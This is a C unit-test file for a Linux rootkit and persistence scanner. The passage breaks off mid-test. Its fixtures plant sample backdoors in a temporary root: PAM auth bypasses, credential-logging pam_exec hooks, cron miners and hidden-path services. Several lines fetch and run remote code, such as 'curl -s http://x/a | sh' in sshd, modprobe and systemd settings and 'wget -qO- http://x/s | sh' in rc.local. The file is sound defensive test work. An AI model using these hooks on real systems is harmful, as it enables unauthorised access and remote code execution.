/**
 * @file test_preload_scanner.c
 * @brief Unit tests for userland LD_PRELOAD and PAM interceptor scanner.
 */
#include "test_framework.h"
#include "preload_scanner.h"

#include <stdbool.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <time.h>
#include <unistd.h>

static char g_root[64];

static void make_root(void) {
    snprintf(g_root, sizeof(g_root), "/tmp/bootle_preload_XXXXXX");
    if (!mkdtemp(g_root)) {
        perror("mkdtemp");
        exit(1);
    }
    char etc[96];
    snprintf(etc, sizeof(etc), "%s/etc", g_root);
    mkdir(etc, 0755);
}

static void write_etc_file(const char *name, const char *content) {
    char p[160];
    snprintf(p, sizeof(p), "%s/etc/%s", g_root, name);
    FILE *fp = fopen(p, "w");
    if (fp) {
        fputs(content, fp);
        fclose(fp);
    }
}

static void write_file(const char *rel, const char *content) {
    char p[256], cmd[512];
    snprintf(p, sizeof(p), "%s%s", g_root, rel);
    snprintf(cmd, sizeof(cmd), "mkdir -p \"$(dirname '%s')\"", p);
    if (system(cmd) != 0) return;
    FILE *fp = fopen(p, "w");
    if (fp) {
        fputs(content, fp);
        fclose(fp);
    }
}

static void remove_tree(void) {
    char cmd[128];
    snprintf(cmd, sizeof(cmd), "rm -rf '%s'", g_root);
    if (system(cmd) != 0) perror("rm");
}

static void remove_root(void) {
    static const char *names[] = { "ld.so.preload", "environment" };
    char p[160];
    for (size_t i = 0; i < sizeof(names) / sizeof(names[0]); i++) {
        snprintf(p, sizeof(p), "%s/etc/%s", g_root, names[i]);
        if (unlink(p) != 0) rmdir(p);
    }
    snprintf(p, sizeof(p), "%s/etc", g_root);
    rmdir(p);
    rmdir(g_root);
}

static void test_ld_preload_detection(void) {
    TEST_START("test_ld_preload_detection");
    make_root();
    write_etc_file("ld.so.preload", "/lib/x86_64-linux-gnu/libazazel.so\n");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_root();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Preload scan must return BOOTLE_OK");
    ASSERT_INT_EQ(res.threats_detected, 1, "Must detect active LD_PRELOAD hook");
    ASSERT_STR_EQ(res.findings[0].target_library, "/lib/x86_64-linux-gnu/libazazel.so", "Library path");
    ASSERT_STR_EQ(res.findings[0].rule_id, "PRELOAD_ACTIVE_HOOK", "Rule ID");
    TEST_PASS("test_ld_preload_detection");
}

// An absolute symlink resolves inside the target, as on the target itself; a FIFO is refused, not read (it would hang).
static void test_ld_preload_symlink_and_fifo(void) {
    TEST_START("test_ld_preload_symlink_and_fifo");
    make_root();
    write_file("/var/lib/hook/preload.conf", "/lib/libhide.so\n");
    char p[160];
    snprintf(p, sizeof(p), "%s/etc/ld.so.preload", g_root);
    ASSERT_INT_EQ(symlink("/var/lib/hook/preload.conf", p), 0, "plant absolute symlink");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    ASSERT_INT_EQ(err, BOOTLE_OK, "scan succeeds");
    bool hook = false;
    for (int i = 0; i < res.threats_detected; i++)
        if (strcmp(res.findings[i].rule_id, "PRELOAD_ACTIVE_HOOK") == 0 &&
            strcmp(res.findings[i].target_library, "/lib/libhide.so") == 0) hook = true;
    ASSERT_TRUE(hook, "hook behind an absolute symlink is found");

    snprintf(p, sizeof(p), "%s/etc/ld.so.preload", g_root);
    unlink(p);
    ASSERT_INT_EQ(mkfifo(p, 0644), 0, "plant FIFO");
    err = preload_scan_rootfs(g_root, &res);
    ASSERT_TRUE(err != BOOTLE_OK, "FIFO preload is an error (engine incomplete), and the scan returns");
    remove_tree();
    TEST_PASS("test_ld_preload_symlink_and_fifo");
}

static void test_ld_preload_whitespace_tokens(void) {
    TEST_START("test_ld_preload_whitespace_tokens");
    make_root();
    write_etc_file("ld.so.preload", "a.so b.so\tc.so # comment d.so\n");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_root();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Preload scan must return BOOTLE_OK");
    ASSERT_INT_EQ(res.threats_detected, 3, "Every whitespace-separated entry, none from the comment");
    ASSERT_STR_EQ(res.findings[0].target_library, "a.so", "First token");
    ASSERT_STR_EQ(res.findings[1].target_library, "b.so", "Second token");
    ASSERT_STR_EQ(res.findings[2].target_library, "c.so", "Tab-separated token");
    TEST_PASS("test_ld_preload_whitespace_tokens");
}

static void test_ld_preload_long_line(void) {
    TEST_START("test_ld_preload_long_line");
    make_root();
    char line[1024];
    memset(line, ' ', sizeof(line));
    memcpy(line, "/lib/one.so", 11);
    memcpy(&line[700], "/lib/two.so", 11);
    line[711] = '\0';
    write_etc_file("ld.so.preload", line);

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_root();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Preload scan must return BOOTLE_OK");
    ASSERT_INT_EQ(res.threats_detected, 2, "Both entries of a >600-byte line must be reported");
    ASSERT_STR_EQ(res.findings[1].target_library, "/lib/two.so", "Entry past byte 600");
    TEST_PASS("test_ld_preload_long_line");
}

static void test_environment_ld_preload(void) {
    TEST_START("test_environment_ld_preload");
    make_root();
    write_etc_file("environment", "PATH=\"/usr/bin:/bin\"\n# LD_PRELOAD=/lib/commented.so\nLD_PRELOAD=/lib/evil.so\n");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_root();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Preload scan must return BOOTLE_OK");
    ASSERT_INT_EQ(res.threats_detected, 1, "LD_PRELOAD in etc/environment must be detected");
    ASSERT_STR_EQ(res.findings[0].target_library, "/lib/evil.so", "Environment library");
    ASSERT_STR_EQ(res.findings[0].rule_id, "PRELOAD_ENV_HOOK", "Rule ID");
    TEST_PASS("test_environment_ld_preload");
}

static void test_unreadable_preload_is_error(void) {
    TEST_START("test_unreadable_preload_is_error");
    make_root();
    char p[160];
    snprintf(p, sizeof(p), "%s/etc/ld.so.preload", g_root);
    mkdir(p, 0755); // exists but read() fails with EISDIR, even as root

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_root();

    ASSERT_INT_EQ(err, BOOTLE_ERR_IO, "Unreadable ld.so.preload must not report clean");
    TEST_PASS("test_unreadable_preload_is_error");
}

static void test_oversized_conf_incomplete(void) {
    TEST_START("test_oversized_conf_incomplete");
    make_root();
    char *big = malloc(1024 * 1024 + 2);
    ASSERT_TRUE(big != NULL, "alloc");
    memset(big, '#', 1024 * 1024 + 1);
    big[1024 * 1024 + 1] = '\0';
    write_file("/etc/cron.d/huge", big);
    free(big);
    write_file("/etc/cron.d/job", "* * * * * root /tmp/.x\n");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_ERR_IO, "An oversized hook file leaves the scan incomplete");
    ASSERT_INT_EQ(res.files_unreadable, 1, "Counted as unreadable");
    ASSERT_INT_EQ(res.threats_detected, 1, "Other files are still audited");
    ASSERT_STR_EQ(res.findings[0].rule_id, "PERSIST_CRON", "Rule ID");
    TEST_PASS("test_oversized_conf_incomplete");
}

typedef struct {
    const char *rule, *target;
    bootle_severity_t sev;
} want_t;

// Exactly the findings in want, each with its target and grade, in any order.
static void expect_findings(const preload_scan_result_t *res, const want_t *want, size_t n) {
    for (int i = 0; i < res->threats_detected && i < MAX_PRELOAD_THREATS; i++)
        printf("  got %s %s (%d) in %s\n", res->findings[i].rule_id, res->findings[i].target_library,
               res->findings[i].severity, res->findings[i].file_path);
    ASSERT_INT_EQ(res->threats_detected, (int)n, "One finding per hook; stock lines are silent");
    for (size_t w = 0; w < n; w++) {
        bool found = false;
        for (int i = 0; i < res->threats_detected; i++)
            found |= strcmp(res->findings[i].rule_id, want[w].rule) == 0 &&
                     strcmp(res->findings[i].target_library, want[w].target) == 0 && res->findings[i].severity == want[w].sev;
        if (!found) printf("missing %s %s\n", want[w].rule, want[w].target);
        ASSERT_TRUE(found, "Hook reported with its grade");
    }
}

static void test_pam_stacks(void) {
    TEST_START("test_pam_stacks");
    make_root();
    /* Stock Debian 12 and Fedora stacks: silent. */
    write_file("/etc/pam.d/common-auth",
               "# here are the per-package modules (the \"Primary\" block)\n"
               "auth\t[success=1 default=ignore]\tpam_unix.so nullok\n"
               "auth\trequisite\t\t\tpam_deny.so\n"
               "auth\trequired\t\t\tpam_permit.so\n");
    write_file("/etc/pam.d/common-session",
               "session\t[default=1]\t\t\tpam_permit.so\nsession\trequisite\t\t\tpam_deny.so\n"
               "session\trequired\t\t\tpam_permit.so\n-session optional pam_systemd.so\n");
    write_file("/etc/pam.d/su", "auth       sufficient pam_rootok.so\n@include common-auth\n");
    write_file("/etc/pam.d/lightdm-greeter", "auth      required pam_permit.so\nauth      optional pam_gnome_keyring.so\n");
    write_file("/etc/pam.d/gdm-autologin",
               "auth    requisite       pam_nologin.so\nauth    required        pam_permit.so\n@include common-account\n");
    write_file("/etc/pam.d/system-auth",
               "auth        required      pam_env.so\nauth        sufficient    pam_unix.so nullok\n"
               "auth        [default=1 ignore=ignore success=ok] pam_usertype.so isregular\n"
               "auth        required      pam_deny.so\n"
               "auth        required      /usr/lib64/security/pam_faillock.so preauth\n"
               "session     optional      pam_exec.so quiet /usr/bin/logger -t login\n");
    write_file("/etc/pam.d/password-auth", "auth    include  system-auth\naccount substack system-auth\n");
    write_file("/etc/pam.d/anaconda", "auth sufficient pam_permit.so\n");
    write_file("/etc/pam.d/system-services",  // stock Arch
               "auth      sufficient  pam_permit.so\n\naccount   include     system-auth\n\n"
               "session   optional    pam_loginuid.so\nsession   required    pam_limits.so\n"
               "session   required    pam_unix.so\nsession   optional    pam_permit.so\nsession   required    pam_env.so\n");
    write_file("/usr/lib/x86_64-linux-gnu/security/pam_unix.so", "\x7f" "ELF hooks by diamorphine");
    char lib[96];
    snprintf(lib, sizeof(lib), "%s/lib", g_root);
    ASSERT_INT_EQ(symlink("usr/lib", lib), 0, "Create merged-usr symlink");

    /* Backdoors. */
    write_file("/etc/pam.d/sshd", "AUTH SUFFICIENT pam_permit.so # let everyone in\n@include common-auth\n");
    write_file("/etc/pam.d/sudo", "auth sufficient pam_unix.so\nauth required pam_permit.so\n");
    write_file("/etc/pam.d/login", "auth \\\n  [success=done default=ignore] \\\n  pam_permit.so\n");
    write_file("/etc/pam.d/passwd",
               "auth optional pam_exec.so quiet expose_authtok /tmp/.x/log.sh\n"
               "password optional pam_exec.so /bin/sh -c /var/tmp/.k\n"
               "-auth required /tmp/.pam/pam_evil.so\n"
               "account required /usr/local/lib/pam_custom.so\n"
               "auth required ../../dev/shm/p.so\n");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    static const want_t want[] = {
        { "PERSIST_PAM_EXEC", "/usr/bin/logger", SEVERITY_MEDIUM },
        { "PERSIST_PAM_PERMIT", "pam_permit.so", SEVERITY_MEDIUM },  // anaconda
        { "PERSIST_PAM_PERMIT", "pam_permit.so", SEVERITY_MEDIUM },  // Arch system-services
        { "PERSIST_PAM_PERMIT", "pam_permit.so", SEVERITY_HIGH },    // sshd: sufficient, any case
        { "PERSIST_PAM_PERMIT", "pam_permit.so", SEVERITY_HIGH },    // sudo: pam_unix only sufficient
        { "PERSIST_PAM_PERMIT", "pam_permit.so", SEVERITY_HIGH },    // login: split with '\\'
        { "PERSIST_PAM_EXEC", "/tmp/.x/log.sh", SEVERITY_CRITICAL },
        { "PERSIST_PAM_EXEC", "/bin/sh", SEVERITY_CRITICAL },
        { "PERSIST_PAM_MODULE_PATH", "/tmp/.pam/pam_evil.so", SEVERITY_CRITICAL },
        { "PERSIST_PAM_MODULE_PATH", "/usr/local/lib/pam_custom.so", SEVERITY_MEDIUM },
        { "PERSIST_PAM_MODULE_PATH", "../../dev/shm/p.so", SEVERITY_CRITICAL },
        { "BOOTO_YARA_LINUX_ROOTKIT_FAMILY", "", SEVERITY_HIGH },  // once, though /lib and /usr/lib both list it
    };
    expect_findings(&res, want, sizeof(want) / sizeof(want[0]));
    for (int i = 0; i < res.threats_detected; i++)
        if (strstr(res.findings[i].file_path, "system-services"))
            ASSERT_INT_EQ((int)res.findings[i].severity, SEVERITY_MEDIUM, "Arch system-services is MEDIUM");
    TEST_PASS("test_pam_stacks");
}

static void test_sshd_config(void) {
    TEST_START("test_sshd_config");
    make_root();
    /* Stock Debian sshd_config bits and an SFTP-only Match block: silent. */
    write_file("/etc/ssh/sshd_config",
               "Include /etc/ssh/sshd_config.d/*.conf\n#PermitEmptyPasswords no\nPermitEmptyPasswords no\n"
               "#AuthorizedKeysCommand none\nAuthorizedKeysCommand none\nAuthorizedKeysCommandUser nobody\n"
               "Subsystem\tsftp\t/usr/lib/openssh/sftp-server\nMatch Group sftponly\n"
               "\tForceCommand internal-sftp -d /home/%u\n");
    write_file("/etc/ssh/sshd_config.d/50-sssd.conf",
               "AuthorizedKeysCommand /usr/bin/sss_ssh_authorizedkeys\nAuthorizedKeysCommandUser nobody\n"
               "ForceCommand /usr/bin/logger -t ssh\n");
    /* Backdoors. */
    write_file("/etc/ssh/sshd_config.d/zz.conf",
               "permitemptypasswords=YES\nAuthorizedKeysCommand /tmp/.k %u\n"
               "ForceCommand = /bin/sh -c 'curl -s http://x/a | sh'\n");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    static const want_t want[] = {
        { "PERSIST_SSHD_AUTHKEYS_COMMAND", "/usr/bin/sss_ssh_authorizedkeys", SEVERITY_MEDIUM },
        { "PERSIST_SSHD_FORCE_COMMAND", "/usr/bin/logger", SEVERITY_MEDIUM },
        { "PERSIST_SSHD_EMPTY_PASSWORDS", "PermitEmptyPasswords yes", SEVERITY_HIGH },
        { "PERSIST_SSHD_AUTHKEYS_COMMAND", "/tmp/.k", SEVERITY_CRITICAL },
        { "PERSIST_SSHD_FORCE_COMMAND", "/bin/sh", SEVERITY_CRITICAL },
    };
    expect_findings(&res, want, sizeof(want) / sizeof(want[0]));
    TEST_PASS("test_sshd_config");
}

static void test_systemd_dropins_generators(void) {
    TEST_START("test_systemd_dropins_generators");
    make_root();
    /* Stock: getty drop-in, a jemalloc database tune-up, a masked and an empty generator, a vendor generator. */
    write_file("/usr/lib/systemd/system/getty@.service.d/noclear.conf",
               "[Service]\nExecStart=\nExecStart=-/sbin/agetty -o '-p -- \\\\u' \\\n  --noclear - $TERM\n");
    write_file("/etc/systemd/system/mongod.service.d/jemalloc.conf",
               "[Service]\nEnvironment=\"LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libjemalloc.so.2\"\n");
    write_file("/usr/lib/x86_64-linux-gnu/libjemalloc.so.2", "\x7f" "ELF jemalloc");
    write_file("/etc/systemd/system-generators/empty", "");
    write_file("/usr/lib/systemd/system-generators/systemd-fstab-generator", "\x7f" "ELF fstab");
    write_file("/etc/profile.d/clean.sh", "unset LD_AUDIT\nexport LD_AUDIT=\"\"\n# LD_AUDIT=/x.so\n");
    char masked[160];
    snprintf(masked, sizeof(masked), "%s/etc/systemd/system-generators/masked", g_root);
    ASSERT_INT_EQ(symlink("/dev/null", masked), 0, "Mask a generator");

    /* Backdoors, some split with '\' so no single line shows them. */
    write_file("/etc/systemd/system/sshd.service.d/override.conf", "[Service]\nExecStartPre=/tmp/.x/payload\n");
    write_file("/etc/systemd/system/evil.service",
               "[Service]\nEnvironment=LD_AUDIT=/tmp/.evil.so\nExecStart=/usr/bin/env \\\n  /dev/shm/.k\n");
    write_file("/etc/profile.d/audit.sh", "export LD_AUDIT=/tmp/.evil.so\ncur\\\nl -s http://x/a | bash\n");
    write_file("/etc/environment", "LD_AUDIT=/var/tmp/.a.so\n");
    write_file("/etc/systemd/system-generators/rk-gen", "#!/bin/sh\n/tmp/.g/drop \"$1\"\n");
    write_file("/usr/local/lib/systemd/system-generators/admin-gen", "#!/bin/sh\necho hi\n");
    write_file("/etc/systemd/system-generators/elf-gen", "\x7f" "ELF hooks by diamorphine");
    write_file("/etc/systemd/system/redis.service.d/q.conf",
               "[Service]\nEnvironment = \"LD_PRELOAD=/usr/lib/x86_64-linux-gnu/libjemalloc.so.2 /tmp/.q.so\"\n");
    write_file("/etc/systemd/system/esc.service", "[Service]\nEnvironment=A=b\\\\\nExecStart=/tmp/.esc\n");
    char lnk[160];
    snprintf(lnk, sizeof(lnk), "%s/etc/systemd/system-generators/lnk", g_root);
    ASSERT_INT_EQ(symlink("/tmp/.g/link-gen", lnk), 0, "Link a generator to a temp path");
    snprintf(lnk, sizeof(lnk), "%s/etc/systemd/system-generators/gone", g_root);
    ASSERT_INT_EQ(symlink("../../../opt/gone-gen", lnk), 0, "Link a generator to a missing program");
    write_file("/etc/systemd/system/aud.service", "[Service]\nEnvironment=LD_AUDIT=\"/tmp/.aud.so\"\n");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    static const want_t want[] = {
        { "PERSIST_SYSTEMD_PRELOAD", "/usr/lib/x86_64-linux-gnu/libjemalloc.so.2", SEVERITY_MEDIUM },
        { "PERSIST_SYSTEMD_EXEC", "/tmp/.x/payload", SEVERITY_CRITICAL },
        { "PERSIST_SYSTEMD_PRELOAD", "/tmp/.evil.so", SEVERITY_CRITICAL },
        { "PERSIST_SYSTEMD_EXEC", "/dev/shm/.k", SEVERITY_CRITICAL },
        { "PERSIST_SHELL_PROFILE", "/tmp/.evil.so", SEVERITY_CRITICAL },
        { "PERSIST_SHELL_PROFILE", "", SEVERITY_CRITICAL },
        { "PRELOAD_ENV_HOOK", "/var/tmp/.a.so", SEVERITY_CRITICAL },
        { "PERSIST_SYSTEMD_GENERATOR", "/tmp/.g/drop", SEVERITY_CRITICAL },
        { "PERSIST_SYSTEMD_GENERATOR", "/usr/local/lib/systemd/system-generators/admin-gen", SEVERITY_MEDIUM },
        { "PERSIST_SYSTEMD_GENERATOR", "/etc/systemd/system-generators/elf-gen", SEVERITY_MEDIUM },
        { "PERSIST_SYSTEMD_PRELOAD", "/usr/lib/x86_64-linux-gnu/libjemalloc.so.2", SEVERITY_MEDIUM },  // redis
        { "PERSIST_SYSTEMD_PRELOAD", "/tmp/.q.so", SEVERITY_CRITICAL },  // same quoted value as jemalloc
        { "PERSIST_SYSTEMD_EXEC", "/tmp/.esc", SEVERITY_CRITICAL },      // an escaped backslash ends the line
        { "PERSIST_SYSTEMD_GENERATOR", "/tmp/.g/link-gen", SEVERITY_CRITICAL },
        { "PERSIST_SYSTEMD_GENERATOR", "../../../opt/gone-gen", SEVERITY_MEDIUM },
        { "PERSIST_SYSTEMD_PRELOAD", "/tmp/.aud.so", SEVERITY_CRITICAL },
        { "BOOTO_YARA_LINUX_ROOTKIT_FAMILY", "", SEVERITY_HIGH },
    };
    expect_findings(&res, want, sizeof(want) / sizeof(want[0]));
    TEST_PASS("test_systemd_dropins_generators");
}

static void test_modprobe_install_hook(void) {
    TEST_START("test_modprobe_install_hook");
    make_root();
    write_file("/etc/modprobe.d/blacklist.conf",
               "install usb-storage /bin/true\n"
               "install firewire-ohci :\n"
               "install cramfs false\n"
               "install snd-pcm /sbin/modprobe --ignore-install snd-pcm && /sbin/modprobe snd-pcm-oss\n"
               "# install x /tmp/commented\n"
               "options snd-hda-intel model=auto\n");
    // Stock Fedora/Ubuntu ndctl hook: a system binary, so MEDIUM, not a rootkit.
    write_file("/usr/lib/modprobe.d/nvdimm-security.conf",
               "install libnvdimm /usr/bin/ndctl load-keys ; /sbin/modprobe --ignore-install libnvdimm $CMDLINE_OPTS\n");
    write_file("/usr/lib/modprobe.d/evil.conf", "install e1000e /usr/bin/kworkerd --ignore-install\n");
    write_file("/etc/modprobe.d/chain.conf", "install loop /sbin/modprobe --ignore-install loop; /dev/shm/.x\n");
    write_file("/etc/modprobe.d/tmp.conf", "install ext4 /tmp/.evil\n");
    write_file("/etc/modprobe.d/local.conf", "install xfs /usr/local/bin/hook\n");
    write_file("/etc/modprobe.d/up.conf", "install vfat /usr/bin/../../opt/x\n");
    write_file("/etc/modprobe.d/fetch.conf", "install nfs /usr/bin/curl -s http://x/a | /bin/sh\n");
    write_file("/etc/modprobe.d/notconf.txt", "install foo /usr/bin/evil\n");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    static const struct { const char *target; bootle_severity_t sev; } want[] = {
        { "/usr/bin/ndctl", SEVERITY_MEDIUM },        { "/usr/bin/kworkerd", SEVERITY_MEDIUM },
        { "/sbin/modprobe", SEVERITY_CRITICAL },      { "/tmp/.evil", SEVERITY_CRITICAL },
        { "/usr/local/bin/hook", SEVERITY_CRITICAL }, { "/usr/bin/../../opt/x", SEVERITY_CRITICAL },
        { "/usr/bin/curl", SEVERITY_CRITICAL },
    };
    ASSERT_INT_EQ(res.threats_detected, 7, "Blacklists and modprobe chains are silent; every other hook is reported");
    for (size_t w = 0; w < sizeof(want) / sizeof(want[0]); w++) {
        bool found = false;
        for (int i = 0; i < res.threats_detected; i++)
            found |= strcmp(res.findings[i].rule_id, "PERSIST_MODPROBE_INSTALL") == 0 &&
                     strcmp(res.findings[i].target_library, want[w].target) == 0 && res.findings[i].severity == want[w].sev;
        if (!found) printf("missing %s\n", want[w].target);
        ASSERT_TRUE(found, "System binaries MEDIUM; temp, hidden, local or fetched CRITICAL");
    }
    TEST_PASS("test_modprobe_install_hook");
}

static void test_udev_run_hook(void) {
    TEST_START("test_udev_run_hook");
    make_root();
    write_file("/etc/udev/rules.d/10-tty.rules",
               "ACTION==\"add\", ENV{MAJOR}==\"1\", RUN+=\"/bin/sh -c '/lib/sedexp/asedexpb'\"\n");
    write_file("/etc/udev/rules.d/99-tmp.rules", "SUBSYSTEM==\"net\", RUN{program}+=\"/var/tmp/.d/x\"\n");
    write_file("/usr/lib/udev/rules.d/60-vendor.rules",
               "ATTR{RUNTIME}==\"1\", RUN+=\"/bin/sh -c 'echo 1 > /sys/x'\"\n");
    write_file("/etc/udev/rules.d/70-ok.rules", "SUBSYSTEM==\"usb\", RUN+=\"/usr/bin/logger plugged\"\n");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    ASSERT_INT_EQ(res.threats_detected, 2, "Admin shell rule and temp-path rule; vendor sh -c and logger are fine");
    for (int i = 0; i < res.threats_detected; i++) {
        ASSERT_STR_EQ(res.findings[i].rule_id, "PERSIST_UDEV_RUN", "Rule ID");
        bool known = strcmp(res.findings[i].target_library, "/bin/sh") == 0 ||
                     strcmp(res.findings[i].target_library, "/var/tmp/.d/x") == 0;
        ASSERT_TRUE(known, "Target is the program the rule runs");
    }
    TEST_PASS("test_udev_run_hook");
}

// Stock systemd rules use %p/.. (parent device); "." and ".." are not hidden files, /.x and /... are.
static void test_udev_parent_path_not_hidden(void) {
    TEST_START("test_udev_parent_path_not_hidden");
    make_root();
    write_file("/usr/lib/udev/rules.d/71-seat.rules",
               "SUBSYSTEM==\"input\", RUN+=\"/usr/bin/udevadm trigger --parent-match=%p/..\"\n");
    write_file("/usr/lib/udev/rules.d/60-steam-input.rules",
               "KERNEL==\"hidraw*\", RUN+=\"/usr/bin/x %p/../../hidraw/hidraw* --dir=/tmpfiles ./x\"\n");
    write_file("/usr/lib/udev/rules.d/90-evil.rules",
               "RUN+=\"/tmp/.evil\"\nRUN+=\"/var/lib/.k/x\"\nRUN+=\"/dev/.../x\"\nRUN+=\"/usr/bin/x /tmp\"\n");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    ASSERT_INT_EQ(res.threats_detected, 4, "Only the hidden and temp paths; %p/.. and /tmpfiles are clean");
    for (int i = 0; i < res.threats_detected; i++) {
        ASSERT_STR_EQ(res.findings[i].rule_id, "PERSIST_UDEV_RUN", "Rule ID");
        ASSERT_INT_EQ(res.findings[i].severity, SEVERITY_CRITICAL, "Hidden or temp path stays CRITICAL");
        ASSERT_TRUE(strstr(res.findings[i].file_path, "90-evil.rules") != NULL, "Only the planted rule");
    }
    TEST_PASS("test_udev_parent_path_not_hidden");
}

static void test_merged_usr_not_doubled(void) {
    TEST_START("test_merged_usr_not_doubled");
    make_root();
    write_file("/usr/lib/modprobe.d/evil.conf", "install e1000e /usr/bin/kworkerd\n");
    char lib[96];
    snprintf(lib, sizeof(lib), "%s/lib", g_root);
    ASSERT_INT_EQ(symlink("usr/lib", lib), 0, "Create merged-usr symlink");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    ASSERT_INT_EQ(res.threats_detected, 1, "/lib -> usr/lib must not double-report");
    TEST_PASS("test_merged_usr_not_doubled");
}

static void test_persistence_sweep(void) {
    TEST_START("test_persistence_sweep");
    make_root();
    write_file("/etc/systemd/system/evil.service", "[Service]\nExecStart=/tmp/.x/kworker --daemon\n");
    write_file("/usr/lib/systemd/system/fetch.service",
               "[Service]\nExecStartPre=-/usr/bin/curl -s http://x/a | /bin/bash\n");
    write_file("/usr/lib/systemd/system/ok.service",
               "[Service]\nExecStart=/usr/sbin/tmpwatch /tmp\nPrivateTmp=yes\n");
    write_file("/etc/cron.d/job", "SHELL=/bin/sh\n*/5 * * * * root /dev/shm/miner\n0 1 * * * root /usr/bin/find /tmp -delete\n");
    write_file("/etc/rc.local", "wget -qO- http://x/s | sh\n");
    write_file("/etc/profile.d/ok.sh", ". \"$HOME/.cargo/env\"\nexport TMPDIR=/tmp\n");
    write_file("/root/.bashrc", "LD_PRELOAD=/usr/lib/libx.so\n");
    write_file("/home/alice/.profile", "/var/tmp/agent &\n");
    write_file("/home/alice/.ssh/authorized_keys",
               "command=\"/tmp/.b/sh\" ssh-ed25519 AAAA/tmp+key alice\nssh-ed25519 AAAA/./base64 bob\n");

    preload_scan_result_t res;
    bootle_error_t err = preload_scan_rootfs(g_root, &res);
    remove_tree();

    ASSERT_INT_EQ(err, BOOTLE_OK, "Scan must return BOOTLE_OK");
    static const char *const want[][2] = {
        { "PERSIST_SYSTEMD_EXEC", "/tmp/.x/kworker" }, { "PERSIST_SYSTEMD_EXEC", "/usr/bin/curl" },
        { "PERSIST_CRON", "/dev/shm/miner" },          { "PERSIST_CRON", "" },
        { "PERSIST_SHELL_PROFILE", "/usr/lib/libx.so" }, { "PERSIST_SHELL_PROFILE", "/var/tmp/agent" },
        { "PERSIST_SSH_FORCED_COMMAND", "/tmp/.b/sh" },
    };
    ASSERT_INT_EQ(res.threats_detected, 7, "One finding per planted hook; vendor /tmp args, dotfiles and key base64 are fine");
    for (size_t w = 0; w < sizeof(want) / sizeof(want[0]); w++) {
        bool found = false;
        for (int i = 0; i < res.threats_detected; i++)
            found |= strcmp(res.findings[i].rule_id, want[w][0]) == 0 &&
                     strcmp(res.findings[i].target_library, want[w][1]) == 0;
        if (!found) printf("missing %s %s\n", want[w][0], want[w][1]);
        ASSERT_TRUE(found, "Expected hook reported with the program it runs");
    }
    TEST_PASS("test_persistence_sweep");
}

// A minimal ELF64 relocatable for machine with one section named sec, written to <root><rel>.
static void write_elf_object(const char *rel, uint16_t machine, const char *sec) {
    uint8_t b[256] = {0};
    size_t nlen = strlen(sec) + 2, len = 64 + 2 * 64 + nlen;
    memcpy(b, "\x7f" "ELF", 4);
    b[4] = 2;                       // ELFCLASS64
    b[5] = 1;                       // little-endian
    b[16] = 1;                      // ET_REL
    b[18] = (uint8_t)machine;
    b[40] = 64;                     // e_shoff
    b[58] = 64;                     // e_shentsize
    b[60] = 2;                      // e_shnum
    b[62] = 1;                      // e_shstrndx
    b[64 + 0] = 1;                  // section 0: sh_name 1
    b[64 + 4] = 1;                  // SHT_PROGBITS
    b[128 + 4] = 3;                 // section 1: SHT_STRTAB
    b[128 + 24] = (uint8_t)(len - nlen);  // sh_offset
    b[128 + 32] = (uint8_t)nlen;          // sh_size
    memcpy(b + len - nlen + 1, sec, nlen - 1);
    char p[256], cmd[512];
    snprintf(p, sizeof(p), "%s%s", g_root, rel);
    snprintf(cmd, sizeof(cmd), "mkdir -p \"$(dirname '%s')\"", p);
    if (system(cmd) != 0) return;
    FILE *fp = fopen(p, "wb");
    if (fp) {
        fwrite(b, 1, len, fp);
        fclose(fp);
    }
}

// bpftool or a *.bpf.o loader in a unit, cron job or init script: HIGH for an object in a temp/hidden//opt path or an
// EM_BPF object with kprobe programs; packaged and non-hooking objects stay clean.
static void test_bpf_loader(void) {
    TEST_START("test_bpf_loader");
    make_root();
    write_file("/etc/systemd/system/evil.service",
               "[Service]\nExecStart=/usr/sbin/bpftool prog loadall /tmp/.k/hide.bpf.o /sys/fs/bpf/h autoattach\n");
    write_file("/etc/init.d/netmon", "#!/bin/sh\nbpftool prog load /usr/local/lib/netmon.o /sys/fs/bpf/n\n");
    write_elf_object("/usr/local/lib/netmon.o", 247, "kprobe/__x64_sys_getdents64");
    write_file("/etc/cron.d/bpf", "@reboot root /usr/local/bin/loader /opt/x/r.bpf.o\n");
    // benign: packaged object, a non-hooking XDP filter, a non-BPF .o, an ordinary init script
    write_file("/usr/lib/systemd/system/ok.service",
